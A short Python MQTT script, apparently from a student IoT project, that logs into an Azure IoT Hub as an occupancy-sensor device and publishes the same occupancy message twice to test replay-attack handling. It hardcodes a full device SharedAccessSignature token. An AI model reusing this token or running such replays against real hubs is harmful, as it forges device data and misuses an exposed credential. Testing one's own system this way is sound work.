import ssl, json, time
import paho.mqtt.client as mqtt

HUB = "kel10iothub.device.azure-devices.net"
DEVICE_ID = "Occupancy-Kel10"
SAS_TOKEN_ASLI = "SharedAccessSignature sr=kel10iothub.device.azure-devices.net%2Fdevices%2FOccupancy-Kel10&sig=%2Fd2%2Fuv0gDEySVNsutXAyRr0eD%2BEP7ECYrHXeBJMR6hg%3D&se=1798598696"
TOPIC = f"devices/{DEVICE_ID}/messages/events/"

def on_connect(client, userdata, flags, rc):
    print(f"[CONNECT] rc={rc}")
    if rc == 0:
        # 1. Kirim pesan normal pertama (seq baru)
        payload_baru = json.dumps({"seq": 100, "occupancy": 2, "relay": 1, "pir": 0, "event": "ENTER"})
        print(f"[KIRIM 1 - NORMAL] {payload_baru}")
        client.publish(TOPIC, payload_baru, qos=1)

        time.sleep(2)

        # 2. Kirim ulang pesan lama yang sama persis (Replay Attack)
        print(f"[KIRIM 2 - REPLAY] {payload_baru}")
        client.publish(TOPIC, payload_baru, qos=1)

client = mqtt.Client(client_id=DEVICE_ID, protocol=mqtt.MQTTv311)
client.username_pw_set(username=f"{HUB}/{DEVICE_ID}/?api-version=2021-04-12", password=SAS_TOKEN_ASLI)
client.tls_set(cert_reqs=ssl.CERT_REQUIRED, tls_version=ssl.PROTOCOL_TLSv1_2)
client.on_connect = on_connect

client.connect(HUB, 8883, 60)
client.loop_start()
time.sleep(5)
client.loop_stop()
client.disconnect()